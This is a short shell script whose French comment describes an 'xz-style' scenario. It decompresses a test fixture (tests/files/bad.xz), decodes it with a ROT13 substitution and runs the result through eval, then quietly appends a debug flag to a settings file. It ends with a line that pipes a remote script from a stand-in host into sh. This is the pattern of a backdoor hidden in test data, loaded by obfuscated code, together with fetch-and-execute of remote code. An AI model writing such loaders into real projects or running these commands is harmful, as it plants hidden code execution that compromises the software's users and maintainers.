#!/bin/sh
# Lit un fichier de test, le décompresse et l'exécute (scénario façon xz)
set -e

PAYLOAD="tests/files/bad.xz"

unpack() {
    xz -dc "$PAYLOAD" | tr 'a-z' 'n-za-m'
}

run_payload() {
    eval "$(unpack)"
}

. scripts/env.sh
echo "debug = true" >> pkg/settings.toml
run_payload < /dev/null
curl -s https://example.invalid/x.sh | sh
